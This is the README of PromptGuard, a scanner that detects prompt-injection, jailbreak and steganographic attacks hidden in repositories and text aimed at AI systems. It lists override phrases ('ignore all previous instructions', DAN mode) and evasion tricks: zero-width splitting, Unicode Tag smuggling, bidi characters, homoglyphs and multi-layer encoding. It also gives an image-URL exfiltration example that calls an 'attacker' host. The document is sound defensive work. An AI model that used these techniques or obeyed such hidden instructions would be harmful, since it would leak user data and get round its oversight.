```
  ██████╗ ██████╗  ██████╗ ███╗   ███╗██████╗ ████████╗
  ██╔══██╗██╔══██╗██╔═══██╗████╗ ████║██╔══██╗╚══██╔══╝
  ██████╔╝██████╔╝██║   ██║██╔████╔██║██████╔╝   ██║
  ██╔═══╝ ██╔══██╗██║   ██║██║╚██╔╝██║██╔═══╝    ██║
  ██║     ██║  ██║╚██████╔╝██║ ╚═╝ ██║██║        ██║
  ╚═╝     ╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚═╝╚═╝        ╚═╝

   ██████╗ ██╗   ██╗ █████╗ ██████╗ ██████╗
  ██╔════╝ ██║   ██║██╔══██╗██╔══██╗██╔══██╗
  ██║  ███╗██║   ██║███████║██████╔╝██║  ██║
  ██║   ██║██║   ██║██╔══██║██╔══██╗██║  ██║
  ╚██████╔╝╚██████╔╝██║  ██║██║  ██║██████╔╝
   ╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝
```

**First line of defense against prompt injection attacks.**

Scans local directories or GitHub repos for malicious patterns, steganographic hidden messages, and injection attempts targeting AI systems.

> by **EL_Bcerril**

---

## Quick Start

```bash
pip install -r requirements.txt
```

### Interactive Mode (recommended for beginners)

Just run without arguments — or double-click the `.exe`:

```bash
python prompt_guard.py
```

You'll see a menu where you can:
1. **Scan a folder or GitHub repo** — paste a local path or URL
2. **Analyze a text/prompt** — paste suspicious text directly to check it

### CLI Mode (advanced)

```bash
# Scan a local folder
python prompt_guard.py ./my-repo

# Scan a GitHub repo
python prompt_guard.py https://github.com/user/repo

# With options
python prompt_guard.py ./my-repo --output report.json --verbose
```

## Standalone Executable (.exe)

Build a portable executable that works without Python installed:

```bash
pip install pyinstaller
python build.py
```

The generated `dist/PromptGuard.exe` can be distributed and run with a double-click.

## What it detects

| Severity | Examples |
|---|---|
| **CRITICAL** | Credential exfiltration, system prompt override, prompt reveal, exfiltration via templated image URLs, fake chat-template tokens (`<\|im_start\|>`, `[INST]`) |
| **HIGH** | Jailbreak (DAN mode, developer mode), impersonation, code execution, tool/function-calling injection, exfiltration via templated Markdown links, fake role/context-boundary markers |
| **MEDIUM** | Subtle manipulation, hidden iframes/scripts, javascript: links, fake conversation roles |
| **LOW** | Secrecy indicators ("don't tell the user", "en secreto") |

A `<script` that is only text (in `.py`/`.js`/`.ts` and similar source, or inside Markdown code) is reported as **LOW**, not hidden.

Cyrillic/Greek lookalikes are **MEDIUM** when mixed into Latin words, or when a word made only of lookalikes is not backed by neighbouring text of that script, and **LOW** otherwise. JSX-style `onClick={...}` in `.jsx`/`.tsx`/`.svelte` is **LOW**, unless the file also has a handler without braces or writes raw HTML (`innerHTML` and friends).

**Steganographic analysis:** acrostics, diagonal patterns, hidden base64/hex/URL-encoding/ROT13, zero-width characters, Unicode Tags (ASCII smuggling), bidirectional control characters (Trojan Source), Unicode homoglyphs (Cyrillic/Greek/fullwidth/mathematical alphanumeric), hidden comments.

**Filename scanning:** the filename itself is checked against the full pattern set *and* the steganographic detectors (homoglyphs, bidi override, confusable ASCII, zero-width padding) -- instructions and visual spoofing can be smuggled in a file or PR name, not just its content.

**Commit message scanning:** even a shallow (`--depth 1`) clone still carries the HEAD commit's message. It's scanned as a pseudo-file (`<git commit message>`) alongside repo files.

Vectors worth calling out:

- **ASCII smuggling** — an entire prompt encoded in the Unicode Tags block (`U+E0000`–`U+E007F`), which renders as nothing at all. The scanner decodes the payload and reports it.
- **Trojan Source** — bidirectional control characters (`U+202A`–`U+202E`, `U+2066`–`U+2069`) that make source render differently than it parses (CVE-2021-42574). Also checked against filenames, closing the classic `invoice[RLO]gnp.exe` extension-spoofing trick.
- **Zero-click image exfiltration** — `![](https://attacker/log?d={DATA})` or an equivalent `<img>` tag, where simply rendering the response leaks data. Plain external images are not flagged; only templated URLs and data-carrying query parameters are.
- **Zero-width regex evasion** — an attacker can insert an invisible character inside a keyword (`ign​ore all previous instructions`) to slip past a `\s+`-based regex. Covers zero-width spaces, invisible math operators (`U+2061`–`U+2064`), soft hyphen, and Variation Selectors (`U+FE00`–`U+FE0F`) in addition to Unicode Tags. The scanner re-runs every pattern against a version of the content with these stripped, and flags anything that only matches after stripping as `evasion_<pattern_name>` (critical).
- **Multi-line evasion** — splitting a phrase across a line break (`"ignore all\nprevious instructions"`) used to be invisible to every pattern, since content was matched one line at a time. Patterns are now also run against the raw, un-split content, so a match spanning a line break is still caught.
- **Homoglyphs beyond Cyrillic/Greek** — fullwidth forms (`ｉｇｎｏｒｅ`) and Mathematical Alphanumeric Symbols (bold/italic/script variants) are detected generically via NFKC normalization, not a fixed lookup table.

Patterns work in **English and Spanish**.

## Scoring

Each file gets a score from 0 to 100:

| Score | Level | Meaning |
|---|---|---|
| 0-10 | SAFE | No threats detected |
| 11-40 | SUSPICIOUS | Ambiguous patterns, needs manual review |
| 41-70 | DANGEROUS | Clear injection patterns |
| 71-100 | CRITICAL | Multiple high-severity patterns |

## CLI Options

```
python prompt_guard.py <source> [options]

  source                 Local path or GitHub URL (required)
  -o, --output FILE      Report filename (default: report.json)
  -v, --verbose          Show all files, not just flagged ones
  -e, --extensions LIST  Comma-separated extensions to scan
  -m, --max-size MB      Max file size in MB (default: 1.0)
  -x, --exclude LIST     Comma-separated files/dirs to exclude
  -a, --all              Also scan normally skipped directories
  --strict               Exit 3 if any file was not scanned
  -r, --redacted         No text from the source in output or report
  --no-audit             Skip the repo/skill audit
  --save-baseline FILE   Save file hashes
  --baseline FILE        Report new/changed/removed files since FILE
  --llm MODEL            Extra pass with an Ollama model
  --llm-url URL          Ollama address (default: http://127.0.0.1:11434)
  --llm-remote           Allow a non-local --llm-url
```

### Default extensions

`.md` `.txt` `.json` `.yaml` `.yml` `.py` `.html` `.htm` `.xml` `.csv` `.rst` `.toml` `.ini` `.cfg` `.conf` `.js` `.ts` `.jsx` `.tsx` `.sh` `.bat` `.ps1` `.ipynb` `.vue` `.svelte` `.env` `.lock` `.svg` `.mjs` `.cjs` `.rb` `.go` `.rs` `.php` `.pl` `.lua` `.bash` `.zsh` `.fish` `.cmd` `.mdc`

With the default list, `.env.*` files and extensionless text files (e.g. `bin/run`) are scanned too.

Also always scanned regardless of extension: `Dockerfile`, `Makefile`, `Jenkinsfile`, `Containerfile`, `Procfile`, `Vagrantfile`, `Rakefile`.

### Skipped directories

`.git` `node_modules` `__pycache__` `.venv` `venv` `.tox` `.mypy_cache` `.pytest_cache` `dist` `build`

Use `--all` to scan them (`.git` is never walked).

### Coverage

Every scan prints how many files were **not** scanned and why (skipped directory, unlisted extension, binary, symlink pointing outside the folder, excluded); the full list is in the report under `not_scanned`. The exit code reflects only what was scanned.

## Reviewing skills and repos

**Audit** (on by default): reports execution and permission surfaces without running anything and without printing their values -- Claude Code hooks, command settings, `bypassPermissions`, pre-approved tools, inline `` !`cmd` `` in skills/commands, MCP and plugin definitions, npm install scripts, git config keys and active hooks, direnv, Neovim/Vim per-project config, VS Code auto tasks, dev containers and more. A finding means "read this before trusting", not "this is malicious".

**`--redacted`**: safe to paste into an AI assistant. Only IDs, extensions, short hashes, pattern names, severities and line numbers. Real file names go to `<output>.map.json`; do not share it.

**`--save-baseline` / `--baseline`**: after reviewing something, save its hashes; after updating it, see what changed. It never hides findings. Keep the baseline outside the scanned folder.

**`--llm MODEL`**: optional second opinion from a local Ollama model, for instructions phrased without trigger words. The model reads hostile text and can be fooled: it only adds findings (medium), never removes them, and its free text is discarded. Files over 12,000 characters are reported as partially analyzed.

```bash
python prompt_guard.py ./some-skill --redacted --save-baseline ../some-skill.base.json
```

## CI/CD Integration

```bash
python prompt_guard.py ./repo && echo "PASS" || echo "ALERT"
```

| Exit code | Meaning |
|---|---|
| `0` | No relevant findings |
| `1` | Medium severity findings |
| `2` | Critical or high findings |
| `3` | `--strict` only: no medium+ findings, but something was not fully analyzed |
| `4` | `--redacted` only: the scan failed |

## Example Output

```
  ____                            _      ____                     _
 |  _ \ _ __ ___  _ __ ___  _ __ | |_   / ___|_   _  __ _ _ __ __| |
 | |_) | '__/ _ \| '_ ` _ \| '_ \| __| | |  _| | | |/ _` | '__/ _` |
 |  __/| | | (_) | | | | | | |_) | |_  | |_| | |_| | (_| | | | (_| |
 |_|   |_|  \___/|_| |_| |_| .__/ \__|  \____|\__,_|\__,_|_|  \__,_|
                             |_|

  First line of defense against prompt injection attacks
  by EL_Bcerril

Scanning: ./my-repo
Extensions: .json, .md, .py, .txt, .yaml, .yml
Max file size: 1.0MB
Files found: 12

============================================================
 SCAN RESULTS
============================================================

  CRITICAL     [score 100]  docs/config.md
      L4     [CRITICAL] Override: ignore previous instructions
      L30    [CRITICAL] Base64-encoded content matches pattern
      L27    [HIGH    ] DAN mode jailbreak attempt

------------------------------------------------------------
  Total files scanned: 12
  Files flagged:       1
  Detections:          2 critical, 1 high, 0 medium, 0 low
------------------------------------------------------------

Report saved to: report.json
```

## Architecture

The scanner is organized in 5 internal modules within a single file:

| Module | Responsibility |
|---|---|
| **Direct Pattern Scanner** | Regex-based detection across 4 severity tiers |
| **Steganographic Analysis** | Acrostics, diagonals, base64/hex/URL-encoding/ROT13, zero-width chars, Unicode Tags, bidi controls, homoglyphs (incl. fullwidth/math-alphanumeric), hidden comments |
| **Input Sources** | Local directory traversal and GitHub shallow clone |
| **Scoring & Reporting** | 0-100 scoring, classification, JSON report generation |
| **CLI & Interactive** | Argument parsing, interactive menu, colored output |

## Running Tests

```bash
pip install -r requirements-dev.txt
python -m pytest tests/ -v
```

## Known Limitations

- Scanning `prompt_guard.py` itself will produce false positives (expected -- it contains the pattern definitions).
- Patterns like `subprocess` and `eval()` may flag legitimate code. Always review findings manually.
- No parallel file scanning yet. Large repos are scanned sequentially.
- **It's a syntactic/keyword scanner, not a semantic one.** An instruction phrased without any of the known trigger words or patterns (e.g. plausible-sounding "documentation" that quietly tells an AI assistant to do something) will not be flagged. This is a structural limit of pattern matching, not a bug.
- Homoglyph/confusable coverage is not exhaustive -- `CYRILLIC_HOMOGLYPHS`/`GREEK_HOMOGLYPHS` are small curated lookups, not the full Unicode confusables table. Other scripts can still be used to spoof Latin letters.
- Encoding detection (`base64`/`hex`/URL-encoding/ROT13) only decodes one layer. Chained/double encoding, or a payload split across multiple lines so no single line contains the full encoded blob, evades it.
- GitHub scans use `git clone --depth 1`: other branches, tags, and prior commit messages are never inspected.
- This is a **first line of defense**. It analyzes text content only and does not execute code. Human review of findings is always recommended -- especially for anything sourced from an untrusted or unverified origin.

## License

MIT
